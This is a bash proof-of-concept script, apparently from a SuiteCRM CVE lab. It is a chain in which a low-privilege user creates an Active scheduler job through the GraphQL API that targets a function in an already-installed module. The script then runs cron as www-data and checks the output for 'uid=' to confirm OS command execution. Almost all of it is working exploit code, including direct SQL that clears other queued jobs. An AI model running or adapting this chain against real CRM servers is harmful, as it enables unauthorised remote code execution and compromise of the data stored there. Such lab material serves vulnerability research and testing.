#!/usr/bin/env bash
# Chain A variant — low-priv user creates an Active scheduler job whose target is
# a function exported by the already-installed module, then cron runs it as www-data.
#
# Precondition: the module is ALREADY installed (run chain-c-full.sh or step-2-install.sh once).
# This variant does not use the auth=>false entryPoint.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "$0")/lib.sh"

THROTTLE_WAIT="${THROTTLE_WAIT:-35}"

if ! docker exec "$SUITECRM_CONTAINER" test -f \
  /var/www/html/public/legacy/custom/include/CveLabRceLib.php 2>/dev/null; then
  echo "Prerequisite: install the lab module once (chain-c-full.sh or step-2-install.sh)"
  exit 1
fi

CJ=$(mktemp)
trap 'rm -f "$CJ"' EXIT

symfony_login "$CJ" "$LOW_USER" "$LOW_PASS"
XSRF=$(xsrf_of "$CJ")

TS=$(date +%s)
SNAME="lowpriv_rce_${TS}"
export CJ XSRF SNAME

python3 <<'PY'
import json, os, subprocess, sys
cj, xsrf, name = os.environ["CJ"], os.environ["XSRF"], os.environ["SNAME"]
base = os.environ["SUITECRM_BASE"]
body = {
    "query": "mutation($i:saveRecordInput!){saveRecord(input:$i){record{id}}}",
    "variables": {"i": {"module": "schedulers", "attributes": {
        "name": name,
        "job": "function::cvelab_rce_job",
        "status": "Active",
        "date_time_start": "2005-01-01 00:00:00",
        "job_interval": "*::*::*::*::*",
    }}},
}
r = subprocess.run([
    "curl", "-s", "-X", "POST", "-b", cj,
    "-H", f"X-XSRF-TOKEN: {xsrf}",
    "-H", "Content-Type: application/json",
    f"{base}/api/graphql",
    "-d", json.dumps(body),
], capture_output=True, text=True)
d = json.loads(r.stdout)
if d.get("errors"):
    sys.exit(f"graphql errors: {d['errors']}")
print("scheduler created:", d["data"]["saveRecord"]["record"]["id"])
PY

# Let unrelated queued jobs drain so ours is picked up promptly.
maria "UPDATE job_queue SET status='done', resolution='skipped'
      WHERE status IN ('queued','running') AND name NOT LIKE '${SNAME}';" >/dev/null || true

echo "running schedulers (waiting ${THROTTLE_WAIT}s)…"
for attempt in 1 2 3 4 5; do
  sleep "$THROTTLE_WAIT"
  docker exec -u www-data "$SUITECRM_CONTAINER" \
    php /var/www/html/bin/console schedulers:run 2>&1 | tail -2 || true
  OUT=$(maria "SELECT COALESCE(message, resolution) FROM job_queue
               WHERE name='${SNAME}' ORDER BY date_entered DESC LIMIT 1;")
  echo "  attempt $attempt: ${OUT:0:100}"
  if echo "$OUT" | grep -qE 'uid=[0-9]+'; then
    echo "OK: low-priv -> OS command via scheduler"
    exit 0
  fi
done

echo "FAIL: job did not produce command output"
exit 1
